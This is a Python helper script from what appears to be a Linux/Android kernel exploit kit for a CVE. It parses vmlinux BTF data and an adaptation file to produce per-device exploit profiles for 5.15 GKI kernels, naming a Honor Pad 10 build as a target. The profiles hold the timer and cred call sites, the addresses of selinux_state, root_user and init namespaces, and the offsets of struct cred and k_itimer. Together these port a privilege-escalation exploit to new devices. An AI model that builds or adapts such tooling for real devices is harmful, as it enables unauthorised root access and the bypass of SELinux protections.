#!/usr/bin/env python3
"""Generate a ``cve98260_profiles[]`` entry for a new device/build.

Input is the ``adaptation.json`` produced by the upstream ``scripts/adapt.py``
(which resolves the timer/cred call sites and the static symbol addresses).  If
a ``vmlinux`` with BTF is supplied, structure sizes and offsets are read from
it; otherwise 5.15 GKI defaults are used and a warning is printed.

Examples
--------
    python3 scripts/profile_gen.py --adapt adaptation.json --json
    python3 scripts/profile_gen.py --adapt adaptation.json \
        --vmlinux vmlinux.elf --label "Honor Pad 10 HEY3-W09 5.15.194"

The printed entry is meant to be pasted into ``src/kernel_profile.h`` with
``verified`` left at 0 until the exploit actually lands on the device.
"""

import argparse
import json
import struct
import sys

# Defaults for the 5.15 GKI family (see docs/WRITEUP.md).
DEFAULT_LAYOUT = {
    "timer_req": 0x108,
    "timer_alloc": 0x108,
    "cred_req": 0xB0,
    "cred_alloc": 0xC0,
    "cred_uid_off": 4,
    "node_off": 0x78,
}

STRUCT, UNION = 4, 5


def load_btf(path):
    """Return (records, name_of_offset) for a vmlinux .BTF section."""
    from elftools.elf.elffile import ELFFile

    with open(path, "rb") as f:
        elf = ELFFile(f)
        sec = elf.get_section_by_name(".BTF")
        if sec is None:
            raise SystemExit("no .BTF section in %s" % path)
        data = sec.data()

    magic, _ver, _flags, hdr_len = struct.unpack_from("<HBBI", data, 0)
    if magic != 0xEB9F:
        raise SystemExit("bad BTF magic %#x" % magic)
    type_off, type_len, str_off, str_len = struct.unpack_from("<IIII", data, 8)
    types = data[hdr_len + type_off: hdr_len + type_off + type_len]
    strs = data[hdr_len + str_off: hdr_len + str_off + str_len]

    def sname(off):
        end = strs.find(b"\0", off)
        return strs[off:end].decode("utf-8", "replace")

    recs = [None]
    off = 0
    while off < len(types):
        name_off, info, size_type = struct.unpack_from("<III", types, off)
        off += 12
        vlen = info & 0xFFFF
        kind = (info >> 24) & 0x1F
        kflag = (info >> 31) & 1
        if kind in (STRUCT, UNION):
            extra = types[off:off + 12 * vlen]
            off += 12 * vlen
        elif kind == 3:            # array
            extra = types[off:off + 12]
            off += 12
        elif kind == 1:            # int
            extra = types[off:off + 4]
            off += 4
        elif kind == 6:            # enum
            extra = types[off:off + 8 * vlen]
            off += 8 * vlen
        elif kind in (13, 15, 19): # func_proto, datasec, enum64
            width = 8 if kind == 13 else 12
            extra = types[off:off + width * vlen]
            off += width * vlen
        elif kind in (14, 17):     # var, decl_tag
            extra = types[off:off + 4]
            off += 4
        else:
            extra = b""
        recs.append({
            "name": sname(name_off),
            "kind": kind,
            "vlen": vlen,
            "size": size_type,
            "extra": extra,
        })
    return recs, sname


def resolve(recs, tid):
    """Follow typedefs/qualifiers.  Returns (id, record)."""
    while tid:
        r = recs[tid]
        if r["kind"] in (8, 9, 10, 11, 18):
            tid = r["size"]
            continue
        return tid, r
    return 0, None


def find_struct(recs, name):
    for i, r in enumerate(recs):
        if r and r["kind"] in (STRUCT, UNION) and r["name"] == name:
            return i
    return 0


def members(recs, tid):
    tid, r = resolve(recs, tid)
    if not r or r["kind"] not in (STRUCT, UNION):
        return []
    out = []
    for m in range(r["vlen"]):
        name_off, mtype, moff = struct.unpack_from("<III", r["extra"], m * 12)
        out.append((moff & 0xFFFFFF, mtype, name_off))
    return out


def member(recs, tid, want, sname):
    """Return (member type id, byte offset) or (None, None)."""
    tid, r = resolve(recs, tid)
    if not r or r["kind"] not in (STRUCT, UNION):
        return None, None
    for bit_off, mtype, name_off in members(recs, tid):
        if sname(name_off) == want:
            return mtype, bit_off // 8
    return None, None


def btf_layout(path):
    recs, sname = load_btf(path)

    cred_id = find_struct(recs, "cred")
    kit_id = find_struct(recs, "k_itimer")
    task_id = find_struct(recs, "task_struct")
    if not cred_id or not kit_id:
        raise SystemExit("BTF is missing struct cred / k_itimer")

    _t, uid_off = member(recs, cred_id, "uid", sname)
    if uid_off is None:
        raise SystemExit("struct cred has no uid member")

    it_type, it_off = member(recs, kit_id, "it", sname)
    if it_off is None:
        raise SystemExit("struct k_itimer has no it union")

    node_off = None
    for bit_off, mtype, _name_off in members(recs, it_type):
        _st, sub = resolve(recs, mtype)
        if not sub or sub["kind"] not in (STRUCT, UNION):
            continue
        _nt, n_off = member(recs, mtype, "node", sname)
        if n_off is not None:
            node_off = it_off + bit_off // 8 + n_off
            break
    if node_off is None:
        raise SystemExit("cannot locate timerqueue node inside struct k_itimer")

    task_cred = None
    if task_id:
        _t, task_cred = member(recs, task_id, "cred", sname)

    return {
        "timer_req": recs[kit_id]["size"],
        "timer_alloc": recs[kit_id]["size"],
        "cred_req": recs[cred_id]["size"],
        "cred_uid_off": uid_off,
        "node_off": node_off,
        "task_cred_off": task_cred,
    }


def fields_from_adapt(path):
    with open(path, "r", encoding="utf-8") as f:
        doc = json.load(f)
    values = {f["name"]: f.get("value") for f in doc.get("fields", [])}
    return doc, values


def need(values, key):
    v = values.get(key)
    if v is None or v == "" or v == 0:
        raise SystemExit("adaptation.json has no usable %r (UNRESOLVED?)" % key)
    return v


def as_ull(v):
    return int(v, 16) if isinstance(v, str) and v.startswith("0x") else int(v)


def main():
    ap = argparse.ArgumentParser(
        description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--adapt", required=True, help="adaptation.json from scripts/adapt.py")
    ap.add_argument("--vmlinux", help="vmlinux with .BTF (recommended)")
    ap.add_argument("--label", help="human readable profile label")
    ap.add_argument("--verified", action="store_true", help="mark the entry verified")
    ap.add_argument("--json", action="store_true", help="emit JSON instead of a C entry")
    args = ap.parse_args()

    doc, values = fields_from_adapt(args.adapt)
    release = doc.get("release") or values.get("release")
    if not release:
        raise SystemExit("adaptation.json has no release string")

    layout = dict(DEFAULT_LAYOUT)
    if args.vmlinux:
        layout.update({k: v for k, v in btf_layout(args.vmlinux).items() if v is not None})
    else:
        sys.stderr.write("warning: no --vmlinux, using 5.15 layout defaults\n")

    entry = {
        "release": release,
        "label": args.label or "%s (adapted)" % release,
        "verified": 1 if args.verified else 0,
        "timer_site": as_ull(need(values, "timer_site")),
        "timer_low21": as_ull(need(values, "timer_low21")),
        "cred_low21": as_ull(need(values, "cred_low21")),
        "selinux_state": as_ull(need(values, "selinux_state")),
        "root_user": as_ull(need(values, "root_user")),
        "init_user_ns": as_ull(need(values, "init_user_ns")),
        "init_groups": as_ull(need(values, "init_groups")),
        "init_ucounts": as_ull(need(values, "init_ucounts")),
        "timer_req": layout["timer_req"],
        "timer_alloc": layout["timer_alloc"],
        "cred_req": layout["cred_req"],
        "cred_alloc": layout["cred_alloc"],
        "cred_uid_off": layout["cred_uid_off"],
        "node_off": layout["node_off"],
        "task_cred_off": layout.get("task_cred_off"),
    }

    if args.json:
        print(json.dumps(entry, indent=2))
        return

    e = entry
    print("    {")
    print("        /*")
    print("         * %s" % e["label"])
    print("         * layout: %s" % ("BTF" if args.vmlinux else "5.15 defaults"))
    if e["task_cred_off"]:
        print("         * task_struct.cred at +0x%x" % e["task_cred_off"])
    print("         * k_itimer.%s node at +0x%x" %
          ("timerqueue", e["node_off"]))
    print("         */")
    print('        "%s",' % e["release"])
    print('        "%s",' % e["label"])
    print("        %d," % e["verified"])
    print("        0, 0, 0, 0,")
    print("        0x%xULL, 0x%xULL," % (e["timer_site"], e["timer_low21"]))
    print("        0x0ULL, 0x0ULL,")
    print("        0x%xULL," % e["cred_low21"])
    print("        0x%xULL," % e["selinux_state"])
    print("        0x%xULL," % e["root_user"])
    print("        0x%xULL," % e["init_user_ns"])
    print("        0x%xULL," % e["init_groups"])
    print("        0x%xULL," % e["init_ucounts"])
    print("        0x%xULL, 0x%xULL, 0x%xULL, 0x%xULL, %d,"
          % (e["timer_req"], e["timer_alloc"], e["cred_req"],
             e["cred_alloc"], e["cred_uid_off"]))
    print("    },")


if __name__ == "__main__":
    main()
